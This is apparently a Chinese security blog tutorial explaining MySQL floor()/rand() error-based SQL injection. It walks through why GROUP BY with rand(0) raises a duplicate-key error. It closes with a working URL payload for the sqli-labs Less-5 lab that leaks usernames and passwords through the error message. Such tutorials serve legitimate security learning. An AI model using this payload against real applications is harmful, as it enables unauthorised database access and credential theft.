---
title: SQL注入（6）：floor报错
published: 2023-04-10T11:12:11+08:00
category: 网络安全
tags:
  - Web安全
  - SQL注入
draft: false
publish: true
series: "SQL 注入体系"
---

## 涉及到的函数

- rand()函数：随机返回0～1之间的小数

```mysql
select rand();
```

计算结果在0～1之间

```mysql
select rand()*2;
```

计算结果在0～2之间

```mysql
select rand() from users;
```

根据表users的行数随机显示结果

<img src="https://image.icewindy.cn/202304101722772.png" alt="image-20230410172210731" style="zoom:67%;" />

```mysql
select rand(num);
```

将数字num作为种子生成随机数，将可能产生相同的随机数

- floor()函数：小数向下取整数。ceiling()：向上取整数。

```mysql
select floor(rand()*2);
```

结果随机为0或者1

- concat_ws()：将括号内数据用第一个字段连接起来

```mysql
select concat_ws('-', (select database()), floor(rand()*2)) from users;
```

<img src="https://image.icewindy.cn/202304101734955.png" alt="image-20230410173406925" style="zoom:67%;" />

- group by：分组

```mysql
select concat_ws('-', (select database()), floor(rand()*2)) as a from users group by a;
```

![image-20230410173649755](https://image.icewindy.cn/202304101736782.png)

- count()：汇总统计数量

```mysql
select count(*),concat_ws('-', (select database()), floor(rand()*2)) as a from users group by a;
```

利用这个命令我们可以统计分组后各自的总数

<img src="https://image.icewindy.cn/202304101740700.png" alt="image-20230410174042678" style="zoom:80%;" />

**但是**，这个命令偶尔会报错

![image-20230410173926239](https://image.icewindy.cn/202304101739264.png)

这里会出现我们的查询结果`security-1`，这个结果如果我们替换成我们需要的结果，就可以成功达到注入的效果。为了稳定触发这个报错，我们需要了解这个报错的触发原因。

- limit：用于显示指定行数

## 报错触发原理

报错的原因在于统计分组的时候，分组的名字即`security-1`、`security-2`发生了重复，导致了报错。

导致这个报错的真正原因在于：**rand函数在进行分组group by和统计count时可能会多次执行，导致键值key重复。**如何理解这句话呢？我们来阐述一下这整个统计过程

1. `floor(rand()*2)`产生了一列随机数
2. 使用concat_ws进行拼接
3. group by和count进行统计数量，逐一统计计数

问题出现在统计记数这个过程中：

统计时发现key值不存在时，会**重新计算**`concat_ws('-', (select database()), floor(rand(0)*2)) `再填入key内。

- 假设第一次rand得到的是`security-1`，发现不存在，然后重新计算得到`security-1`填入key的空位；
- 第二次我们rand得到了`security-0`，发现也不存在，然后重新计算得到`security-1`，但是**仍然会填入key的空位中**

这就导致了在统计表中出现了两个`security-1`的key，就导致了报错。

有了原理，我们就可以根据原理来稳定使得其报错。使用`rand(num)`得到不随机的随机数，然后尝试出稳定报错的`num`，再次构造上面的语句。

```mysql
select count(*),concat_ws('-', (select database()), floor(rand(0)*2)) as a from users group by a;
```

`from users`的作用是产生足够多次的计算。在注入时，一般会使用行数比较多的默认数据表`information_schema.tables`

这样就得到稳定能够报错的语句，到现在为止，我们只需要修改`(select database())`，改成我们需要的语句就可以利用报错注入SQL了。

## 例子Less-5

对于例子5，我们就直接构造出语句即可：

```url
?id=0' union select 1,count(*),concat_ws('-', (select concat('~',id,username,':',password) from users limit 0,1), floor(rand(0)*2)) as a from information_schema.tables group by a --+
```

利用`limit 0,1`可以将数据逐行显示在错误内

<img src="https://image.icewindy.cn/202304102247655.png" alt="image-20230410224752631" style="zoom:80%;" />
